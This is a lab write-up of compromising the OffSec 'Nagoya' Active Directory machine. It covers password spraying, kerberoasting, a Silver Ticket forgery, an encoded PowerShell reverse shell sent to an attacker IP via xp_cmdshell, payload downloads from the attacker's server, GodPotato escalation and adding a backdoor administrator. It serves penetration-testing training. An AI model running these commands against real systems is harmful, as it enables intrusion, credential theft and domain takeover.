# Lab Report - Nagoya


# Overview 
---
- **Difficulty**: Harder
- **Community Rating**: Very Hard
- **Platform**: Windows - Active Directory
- **Link**: https://portal.offsec.com/machine/nagoya-50426/overview/details

## Resolution Summary 
---
After retrieving a list of names from the web application on port 80, we created a list of valid AD users and sprayed a custom password to gain a foothold on the domain. Having access as `andrea.hayes`, we abused `GenericAll` on successively `svc_helpdesk` then `christopher.lewis` to change their passwords. As `christopher.lewis`, we gained a WinRM session and discovered an MSSQL instance running locally. We exposed it with Ligolo-ng and retrieved a TGS and cracked it since it was kerberoastable. Afterwards, we performed a Silver Ticket attack by impersonating an admin user on the MSSQL service. Following that, we enabled OS command execution and gained a shell as `svc_mssql`, which had `SeImpersonatePrivilege` enabled, allowing us to compromise the domain by leveraging SYSTEM-level command execution to create and add a new user to the administrators' group. 

# Information Gathering 
---
- To begin with, we performed an Nmap scan with the aim of revealing available services on the target. We noticed a web application running on port 80: 
```bash
sudo nmap 192.168.184.21 -p- -vv
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- Upon accessing the web application, we discovered that it exposed a list of employees:
```bash
http://192.168.184.21/Team
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- We saved these names on a text file: 
```bash
curl -s 'http://192.168.184.21/Team' | grep -oP '(?<=<td>)[^<]+' | paste -d' ' - - > names.txt
cat names.txt
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- Afterwards, we generated a list of plausible usernames and validated them, allowing us to retrieve a list of valid usernames: 
```bash
/opt/UserEnum/username-anarchy/username-anarchy -i names.txt > possible_users.txt
kerbrute userenum -d nagoya-industries.com --dc 192.168.184.21 possible_users.txt | awk '/VALID USERNAME:/ {split($NF, a, "@"); print a[1]}' > valid_users.txt
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- Next, we performed a targeted password spraying attack, using clues that could be found on the web application, such as `Nagoya` and `2023`: 
```bash
http://192.168.184.21/
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- Next, we used the [`nagoyaspray`](https://github.com/strikoder/NagoyaSpray) to create a shortlist of passwords to spray using the clues found previously: 
	- Note that, for a more complete approach, we could have included seasons, as well as candidates such as `Welcome1`
	- Tips: If you want to also include the password candidate without any suffixes/prefixes, specify an empty suffix (see below): 
```bash
nagoyaspray -w Nagoya --start 2023 --end 2023 -s ',!,?' -o passwords.txt
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- We sprayed these password candidates and discovered a valid pair of credentials: 
```bash
nxc smb 192.168.184.21 -u valid_users.txt -p passwords.txt | grep +
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- Following that, we gathered Bloodhound data in order to discover potential attack path that could be leveraged to further our access inside the domain: 
```bash
nxc ldap 192.168.184.21 -u andrea.hayes -p 'Nagoya2023' --bloodhound --collection all --dns-server 192.168.184.21
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- We discovered the following attack path, which would allow us to compromise the `christopher.lewis` user, a member of the `Remote Management Users` group: 
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- First, we abuse `GenericAll` over `svc_helpdesk` to change its password: 
```bash
bloodyad -H 192.168.184.21 -d nagoya-industries.com -u andrea.hayes -p 'Nagoya2023' set password svc_helpdesk 'Password123!'
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- Next, we abused `GenericAll` over `christopher.lewis` to change its password: 
```bash
bloodyad -H 192.168.184.21 -d nagoya-industries.com -u svc_helpdesk -p 'Password123!' set password christopher.lewis 'Password123!'
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- Finally, we gained a WinRM shell session as `christopher.lewis`, successfully achieving a foothold on the target: 
```bash
evil-winrm -i 192.168.184.21 -u christopher.lewis -p 'Password123!'
whoami
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- We noticed that an MSSQL instance was running locally on the target: 
```powershell
netstat -ano | findstr TCP
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


- We exposed the local service using Ligolo-ng.
- First, we started a proxy server and created an interface: 
```bash
sudo ./proxy -selfcert
interface_create --name ligolo
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


- Next, we set up a python HTTP server on our attacking machine: 
```bash
python3 -m http.server 80
```

- Afterwards, we downloaded the Ligolo agent on the target and started it: 
```powershell
invoke-webrequest http://192.168.45.173/agent.exe -usebasicparsing -outfile C:\Users\Christopher.Lewis\Documents\agent.exe
.\agent.exe -connect 192.168.45.173:11601 -ignore-cert
```
<p align="center">
  <img src="./assets/Screenshots/15.png" />
</p>


- Finally, we completed our set up by selecting the correct session, starting the tunnel and adding a route to expose services available locally on the target: 
```bash
session
tunnel_start --tun ligolo
interface_add_route --name ligolo --route 240.0.0.1/32
```
<p align="center">
  <img src="./assets/Screenshots/16.png" />
</p>


- Further investigating the domain, we discovered an MSSQL service account `svc_mssql` that was kerberoastable.
- Therefore, we retrieved a TGS: 
```bash
nxc ldap 192.168.184.21 -u andrea.hayes -p 'Nagoya2023' --kerberoasting krb.txt --dns-server 192.168.184.21 --kdcHost 192.168.184.21
```
<p align="center">
  <img src="./assets/Screenshots/17.png" />
</p>


- We saved the TGS and cracked it, allowing us to recover the cleartext password: 
```bash
hashcat -m 13100 mssql_krb.txt ~/Downloads/rockyou.txt
```
<p align="center">
  <img src="./assets/Screenshots/18.png" />
</p>


- Having the cleartext password of the `svc_mssql` account, we aimed to perform a Silver Ticket attack.
- First, since we needed the NTLM hash of the `svc_mssql` account, we could easily generate it: 
```bash
https://codebeautify.org/ntlm-hash-generator#google_vignette
```
<p align="center">
  <img src="./assets/Screenshots/19.png" />
</p>


- Next, we generated a TGS impersonating the Administrator user: 
```bash
ticketer.py -nthash E3A0168BC21CFB88B95C954A5B18F57C -domain-sid S-1-5-21-1969309164-1513403977-1686805993 -domain NAGOYA-INDUSTRIES.COM -spn MSSQL/nagoya.nagoya-industries.com -user-id 500 Administrator
```
<p align="center">
  <img src="./assets/Screenshots/20.png" />
</p>


- We exported the `.ccache` file: 
```bash
export KRB5CCNAME=/tmp/test/Administrator.ccache
```

- Using the newly generated ticket, we authenticated to the MSSQL instance: 
```bash
mssqlclient.py NAGOYA-INDUSTRIES.COM/Administrator@NAGOYA.NAGOYA-INDUSTRIES.COM -k -no-pass -dc-ip 192.168.184.21
```
<p align="center">
  <img src="./assets/Screenshots/21.png" />
</p>


- We could enable `xp_cmdshell` and confirmed that we could run OS commands: 
```bash
enable_xp_cmdshell
xp_cmdshell "whoami"
```
<p align="center">
  <img src="./assets/Screenshots/22.png" />
</p>


- Knowing that, we decided to catch a reverse shell to gain a shell session as the `svc_mssql` user.
- First, we set up a listener: 
```bash
penelope -p 80
```

- Then we executed a PS reverse shell and gained a session as `svc_mssql`: 
```bash
xp_cmdshell "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADQANQAuADEANwAzACIALAA4ADAAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA"
```
<p align="center">
  <img src="./assets/Screenshots/23.png" />
</p>


- Afterwards, we noticed that the account had `SeImpersonatePrivilege` enabled: 
```powershell
whoami /priv
```
<p align="center">
  <img src="./assets/Screenshots/24.png" />
</p>


- Having that in mind, we used the `GodPotato` exploit to the target in order to confirm SYSTEM-level command execution.
- First, we started a python HTTP server on our attacking machine:
```bash
python3 -m http.server 139
```

- Then we downloaded the `GodPotato` exploit on the target: 
```powershell
invoke-webrequest http://192.168.45.173:139/GodPotato-NET4.exe -usebasicparsing -outfile C:\Users\Public\GodPotato.exe
ls C:\Users\Public\
```
<p align="center">
  <img src="./assets/Screenshots/25.png" />
</p>


- Next, we confirmed that we could run SYSTEM-level OS commands: 
```powershell
C:\Users\Public\GodPotato.exe -cmd "whoami"
```
<p align="center">
  <img src="./assets/Screenshots/26.png" />
</p>


- Following that, we created an added a new user to the administrators' group: 
```powershell
C:\Users\Public\GodPotato.exe -cmd "net user hacker Password123! /add"
C:\Users\Public\GodPotato.exe -cmd "net localgroup administrators hacker /add"
net localgroup administrators
```
<p align="center">
  <img src="./assets/Screenshots/27.png" />
</p>


- Finally, we gained a WinRM session as `hacker` and retrieved the flags: 
```bash
evil-winrm -i 192.168.184.21 -u hacker -p 'Password123!'
cat C:\local.txt; cat C:\Users\Administrator\Desktop\proof.txt; whoami; ipconfig
```
<p align="center">
  <img src="./assets/Screenshots/28.png" />
</p>


- Note: I forgot to save the flags, hence why there is no trophy section.
	- The flags are visible on the screenshot above.

# Lessons Learned
---
- When authenticating via Kerberos, prefer using FQDN instead of IP address.
	- Edit your hosts file
